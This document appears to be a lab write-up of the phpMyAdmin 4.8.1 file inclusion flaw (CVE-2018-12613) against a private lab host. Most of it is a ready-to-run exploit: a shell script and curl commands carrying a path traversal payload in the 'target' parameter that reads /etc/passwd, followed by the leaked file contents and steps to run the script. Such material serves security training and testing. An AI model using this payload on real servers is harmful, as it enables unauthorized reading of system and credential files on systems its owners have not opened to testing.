# phpMyAdmin 4.8.1 Remote File Inclusion Vulnerability (CVE-2018-12613)

## phpMyAdmin Site Hosted At: http://10.8.1.12/index.php

```asciidoc
PhpMyAdmin is a free software tool written in PHP, intended to handle the administration of MySQL over the Web. The vulnerability is in the index.php, causing files iclusion vulnerabilitiy.
```

## 

## Initial Recon

Navigating to http://10.8.1.12/index.php reveals running phpMyAdmin portal without login required, likely running in "config" mode:

![landing-page.png](../../images/201be1a9018f46898d269095c3dcaa8f5d3da6dd.png)

## Exploit Script

**exploit.sh**

```bash
#!/usr/bin/env zsh
### REFERENCES ###
# http://10.8.1.12/index.php
# https://cve.pentestfactory.de/?cpe=cpe:2.3:a:phpmyadmin:phpmyadmin:4.8.1:*:*:*:*:*:*:*
# https://nvd.nist.gov/vuln/detail/cve-2018-12613
# https://www.exploit-db.com/exploits/44924
# https://www.phpmyadmin.net/security/PMASA-2018-4/

CMD=(curl -sS 'http://10.8.1.12/index.php?target=db_sql.php?/../../../../../../../../etc/passwd')
CMD=(curl -sS 'http://10.8.1.12/index.php?target=db_sql.php?/../../../../../../etc/passwd')
CMD=(curl -sS 'http://10.8.1.12/index.php?target=db_sql.php?/../../../../etc/passwd')

print -P "\n%F{yellow}Testing CVE-2018-12613%f\n"
print -P "%F{green}${CMD}%f\n"
$CMD | grep -A 20 '"page_content">.*' | grep -v '<'
```

*Testing CVE-2018-12613*

```bash
curl -sS http://10.8.1.12/index.php?target=db_sql.php?/../../../../etc/passwd | grep -A 20 '"page_content">.*' | grep -v '<'
```

```bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/bin/false
var debugSQLInfo = 'null';
```

![exploit.png](../../images/fe5e2f390a4b5c8fdc18ae2eea5d2ba72f17aa3f.png)

## Troubleshooting

If you are having difficulty running the commands, you can simply run the provided `exploit.sh` script:

```bash
chmod +x exploit.sh
```

```bash
./exploit.sh
```

## Background Details on Vulnerability

* https://cve.pentestfactory.de/?cve=CVE-2018-12613

* https://nvd.nist.gov/vuln/detail/cve-2018-12613

* https://www.exploit-db.com/exploits/44924

* https://www.phpmyadmin.net/security/PMASA-2018-4/
